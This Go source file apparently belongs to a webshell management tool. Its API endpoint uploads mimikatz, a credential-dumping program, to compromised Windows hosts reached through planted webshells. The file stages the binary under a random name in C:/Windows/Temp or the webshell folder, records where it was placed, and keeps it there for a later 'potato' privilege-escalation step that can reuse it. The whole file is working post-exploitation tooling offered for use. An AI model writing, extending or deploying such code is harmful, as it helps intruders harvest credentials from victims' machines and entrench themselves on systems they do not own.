// collect_mimikatz_upload.go 提供 mimikatz 的「只上传、不执行」能力。
//
// 与提权前的临时上传不同，这里的文件会保留在目标端，供后续 /api/potato/mimikatz
// 复用（useUploaded=true）。记录按卡片存在 app_kv，刷新页面/重启后仍能显示路径。
package api

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"log/slog"
	"net/http"
	"strings"
	"time"

	"aspartame/internal/engine/fileops"
	"aspartame/internal/engine/privesc"
)

const collectMimikatzUploadKey = "collect_mimikatz_upload_v1"

type mimikatzUploadRecord struct {
	RemotePath string `json:"remotePath"`
	Dir        string `json:"dir"`
	Size       int64  `json:"size,omitempty"`
	Source     string `json:"source,omitempty"`
	Arch       string `json:"arch,omitempty"`
	UploadedAt string `json:"uploadedAt,omitempty"`
}

type mimikatzUploadBook struct {
	Cards map[string]mimikatzUploadRecord `json:"cards"`
}

func (s *Server) loadMimikatzUploadBook(ctx context.Context) *mimikatzUploadBook {
	book := &mimikatzUploadBook{Cards: map[string]mimikatzUploadRecord{}}
	if s.store == nil {
		return book
	}
	raw, err := s.store.Setting(ctx, collectMimikatzUploadKey)
	if err != nil || strings.TrimSpace(raw) == "" {
		return book
	}
	if err := json.Unmarshal([]byte(raw), book); err != nil {
		slog.Warn("creds: mimikatz 上传记录 JSON 损坏，已回退为空", "err", err)
		return &mimikatzUploadBook{Cards: map[string]mimikatzUploadRecord{}}
	}
	if book.Cards == nil {
		book.Cards = map[string]mimikatzUploadRecord{}
	}
	return book
}

func (s *Server) saveMimikatzUploadBook(ctx context.Context, book *mimikatzUploadBook) error {
	if s.store == nil {
		return errors.New("数据层未初始化")
	}
	data, err := json.Marshal(book)
	if err != nil {
		return err
	}
	return s.store.SetSetting(ctx, collectMimikatzUploadKey, string(data))
}

func (s *Server) getMimikatzUploadRecord(ctx context.Context, card string) (mimikatzUploadRecord, bool) {
	if s.store == nil || strings.TrimSpace(card) == "" {
		return mimikatzUploadRecord{}, false
	}
	s.toolsMu.Lock()
	defer s.toolsMu.Unlock()
	rec, ok := s.loadMimikatzUploadBook(ctx).Cards[card]
	return rec, ok
}

func (s *Server) setMimikatzUploadRecord(ctx context.Context, card string, rec mimikatzUploadRecord) error {
	if s.store == nil {
		return errors.New("数据层未初始化")
	}
	s.toolsMu.Lock()
	defer s.toolsMu.Unlock()
	book := s.loadMimikatzUploadBook(ctx)
	book.Cards[card] = rec
	return s.saveMimikatzUploadBook(ctx, book)
}

func (s *Server) clearMimikatzUploadRecord(ctx context.Context, card string) error {
	if s.store == nil {
		return errors.New("数据层未初始化")
	}
	s.toolsMu.Lock()
	defer s.toolsMu.Unlock()
	book := s.loadMimikatzUploadBook(ctx)
	delete(book.Cards, card)
	return s.saveMimikatzUploadBook(ctx, book)
}

func sameUploadDir(a, b string) bool {
	norm := func(p string) string {
		p = strings.TrimSpace(strings.ReplaceAll(p, `\`, "/"))
		return strings.TrimRight(p, "/")
	}
	return norm(a) != "" && strings.EqualFold(norm(a), norm(b))
}

func addUploadDir(list []string, dir string) []string {
	dir = strings.TrimSpace(strings.ReplaceAll(dir, `\`, "/"))
	dir = strings.TrimRight(dir, "/")
	if dir == "" {
		return list
	}
	for _, old := range list {
		if strings.EqualFold(old, dir) {
			return list
		}
	}
	return append(list, dir)
}

type mimikatzUploadRequest struct {
	Name string `json:"name"`
	Dir  string `json:"dir,omitempty"`
}

// handleCollectMimikatzUpload: GET 查询状态 / POST 只上传 / DELETE 清理。
func (s *Server) handleCollectMimikatzUpload(w http.ResponseWriter, r *http.Request) {
	switch r.Method {
	case http.MethodGet:
		s.handleMimikatzUploadStatus(w, r)
	case http.MethodPost:
		s.handleMimikatzUploadCreate(w, r)
	case http.MethodDelete:
		s.handleMimikatzUploadDelete(w, r)
	default:
		methodNotAllowed(w, http.MethodGet, http.MethodPost, http.MethodDelete)
	}
}

func (s *Server) handleMimikatzUploadStatus(w http.ResponseWriter, r *http.Request) {
	if s.store == nil {
		writeError(w, http.StatusServiceUnavailable, "no_store", "数据层未初始化")
		return
	}
	card := s.cardByName(w, r, strings.TrimSpace(r.URL.Query().Get("name")))
	if card == nil {
		return
	}
	rec, ok := s.getMimikatzUploadRecord(r.Context(), card.Name)
	if !ok {
		writeJSON(w, http.StatusOK, map[string]any{
			"success": true, "upload": nil, "exists": false, "checked": false, "message": "",
		})
		return
	}
	exists, checked := false, false
	if s.engine != nil && strings.TrimSpace(rec.RemotePath) != "" {
		ctx, cancel := context.WithTimeout(r.Context(), 15*time.Second)
		defer cancel()
		if hit, err := s.engine.Files().Exists(ctx, card, rec.RemotePath); err == nil {
			exists, checked = hit, true
		} else {
			slog.Debug("creds: mimikatz 远文件校验失败", "card", card.Name, "file", rec.RemotePath, "err", err)
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true, "upload": rec, "exists": exists, "checked": checked, "message": "",
	})
}

func (s *Server) handleMimikatzUploadCreate(w http.ResponseWriter, r *http.Request) {
	if !s.toolReady(w) {
		return
	}
	var req mimikatzUploadRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, strings.TrimSpace(req.Name))
	if card == nil {
		return
	}

	old, hasOld := s.getMimikatzUploadRecord(r.Context(), card.Name)
	ctx, cancel := context.WithTimeout(r.Context(), 5*time.Minute)
	defer cancel()

	info := privesc.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if !info.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "Mimikatz 仅适用于 Windows 目标"})
		return
	}
	data, source, errMsg := s.mimikatzData(ctx, info.Arch)
	if errMsg != "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": errMsg})
		return
	}

	candidates := make([]string, 0, 4)
	candidates = addUploadDir(candidates, req.Dir)
	if hasOld {
		candidates = addUploadDir(candidates, old.Dir)
	}
	candidates = addUploadDir(candidates, "C:/Windows/Temp")
	candidates = addUploadDir(candidates, card.WebshellDir)
	dir, err := s.potatoPrepareDir(ctx, card, candidates)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}

	remote := ""
	if hasOld && strings.TrimSpace(old.RemotePath) != "" && sameUploadDir(old.Dir, dir) {
		remote = old.RemotePath
	}
	if remote == "" {
		remote = privesc.RemoteJoin(dir, "mm_"+randomHex(6)+".exe")
	}

	uctx, tr := s.startTransfer(r, newTransferSpec(r, fileops.KindUpload, card.Name, remote, int64(len(data))))
	defer tr.End(errTransferAbort)
	tr.EnterTarget(card.Name, remote, "mimikatz.exe", int64(len(data)))
	uploadCtx, uploadCancel := context.WithTimeout(uctx, 5*time.Minute)
	defer uploadCancel()
	up := s.engine.Files().Upload(uploadCtx, card, remote, data, true, tr.ProgressFunc())
	if !up.Success {
		tr.End(errors.New(up.Message))
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传 mimikatz 失败: " + up.Message})
		return
	}
	tr.End(nil)

	rec := mimikatzUploadRecord{
		RemotePath: remote,
		Dir:        dir,
		Size:       int64(len(data)),
		Source:     source,
		Arch:       info.Arch,
		UploadedAt: time.Now().Format(time.RFC3339),
	}
	if saveErr := s.setMimikatzUploadRecord(ctx, card.Name, rec); saveErr != nil {
		slog.Warn("creds: 保存 mimikatz 上传记录失败", "card", card.Name, "err", saveErr)
	}
	if hasOld && strings.TrimSpace(old.RemotePath) != "" && !strings.EqualFold(old.RemotePath, remote) {
		if res := s.engine.Files().Delete(ctx, card, old.RemotePath, false); !res.Success {
			slog.Warn("creds: 清理旧 mimikatz 失败", "card", card.Name, "file", old.RemotePath, "msg", res.Message)
		}
	}
	slog.Info("creds: mimikatz 已上传（不执行）", "card", card.Name, "file", remote,
		"bytes", len(data), "source", source, "arch", info.Arch)
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true, "message": "mimikatz 已上传",
		"upload": rec, "exists": true, "checked": true, "source": source,
	})
}

func (s *Server) handleMimikatzUploadDelete(w http.ResponseWriter, r *http.Request) {
	var req mimikatzUploadRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil && !errors.Is(err, io.EOF) {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	name := strings.TrimSpace(req.Name)
	if name == "" {
		name = strings.TrimSpace(r.URL.Query().Get("name"))
	}
	if s.store == nil {
		writeError(w, http.StatusServiceUnavailable, "no_store", "数据层未初始化")
		return
	}
	card := s.cardByName(w, r, name)
	if card == nil {
		return
	}
	rec, ok := s.getMimikatzUploadRecord(r.Context(), card.Name)
	if !ok || strings.TrimSpace(rec.RemotePath) == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": true, "message": "没有上传记录", "deleted": false})
		return
	}
	if !s.toolReady(w) {
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 60*time.Second)
	defer cancel()
	res := s.engine.Files().Delete(ctx, card, rec.RemotePath, false)
	if !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "删除失败: " + res.Message, "deleted": false})
		return
	}
	if err := s.clearMimikatzUploadRecord(ctx, card.Name); err != nil {
		slog.Warn("creds: 清理 mimikatz 上传记录失败", "card", card.Name, "err", err)
	}
	slog.Info("creds: 已删除远端 mimikatz", "card", card.Name, "file", rec.RemotePath)
	writeJSON(w, http.StatusOK, map[string]any{"success": true, "message": "已删除远端 mimikatz", "deleted": true})
}
